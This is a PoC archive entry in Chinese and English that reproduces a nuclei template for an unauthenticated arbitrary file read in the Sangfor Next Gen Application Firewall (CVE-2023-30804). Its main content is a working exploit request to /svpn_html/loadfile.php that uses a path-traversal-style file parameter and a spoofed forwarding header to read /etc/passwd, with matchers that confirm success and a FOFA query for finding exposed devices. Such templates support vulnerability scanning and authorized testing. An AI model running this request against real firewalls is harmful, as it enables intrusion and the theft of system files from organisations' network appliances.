---
title: 'sangfor-nextgen-lfi: Sangfor Next Gen Application Firewall - Arbitary File Read'
cve: ''
severity: 高危
type: ''
vendor: sangfor
product: Sangfor Next Gen Application Firewall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-ngaf-lfi.yaml
biupoc_url: https://poc.biu.life/ti/PoRe52HApxQuTMj9UYYHV66xngBR8AM5vCLqll3OcAirg1ejog8luDqlI1L14wb8ieHnAoFrV85sczSINUqEQzfXlU1l_w31JJ0yLE45hvTptWRpwFI6P8vRMlGcK_h_
references:
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/support/security-advisory/official-advisory-reported-vulnerabilities-sangfor-next-generation-application-firewall-ngaf
- https://vulncheck.com/advisories/sangfor-ngaf-auth-file-disclosure
- https://github.com/advisories/GHSA-rch9-592x-rrw8
- https://nvd.nist.gov/vuln/detail/CVE-2023-30804
- https://cve.imfht.com/detail/CVE-2023-30804
---

# sangfor-nextgen-lfi: Sangfor Next Gen Application Firewall - Arbitary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PoRe52HApxQuTMj9UYYHV66xngBR8AM5vCLqll3OcAirg1ejog8luDqlI1L14wb8ieHnAoFrV85sczSINUqEQzfXlU1l_w31JJ0yLE45hvTptWRpwFI6P8vRMlGcK_h_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor Next Gen Application Firewall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor Next Gen Application Firewall is susceptible to Local File Inclusion as it does not validate the file parameter.

## PoC

```yaml
id: sangfor-nextgen-lfi

info:
  name: Sangfor Next Gen Application Firewall - Arbitary File Read
  author: DhiyaneshDk
  severity: high
  description: |
    Sangfor Next Gen Application Firewall is susceptible to Local File Inclusion as it does not validate the file parameter.
  reference:
    - https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
  classification:
    cpe: cpe:2.3:a:sangfor:next-gen_application_firewall:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: sangfor
    product: next-gen_application_firewall
    fofa-query: title="SANGFOR | NGAF"
  tags: sangfor,lfi,vuln

http:
  - raw:
      - |
        GET /svpn_html/loadfile.php?file=/etc/./passwd HTTP/1.1
        Host: {{Hostname}}
        y-forwarded-for: 127.0.0.1

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:[x*]:0:0"

      - type: word
        part: header
        words:
          - 'filename="passwd"'
          - 'application/octet-stream'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204413515627824bb4032b1ee77a78a3d6758e78b56e619e7408ce4486d7013a0202200e02f7872f2e3a3e4a1ac4c678f56ba41bfd18c50ad2c9af543ef89f470f91b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-nextgen-lfi-sangfor-next-gen-application-firewall-arbitary-file-read.yaml`](../../pocs/2025/2025_sangfor-nextgen-lfi-sangfor-next-gen-application-firewall-arbitary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-ngaf-lfi.yaml
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://www.sangfor.com/support/security-advisory/official-advisory-reported-vulnerabilities-sangfor-next-generation-application-firewall-ngaf
- https://vulncheck.com/advisories/sangfor-ngaf-auth-file-disclosure
- https://github.com/advisories/GHSA-rch9-592x-rrw8
- https://nvd.nist.gov/vuln/detail/CVE-2023-30804
- https://cve.imfht.com/detail/CVE-2023-30804
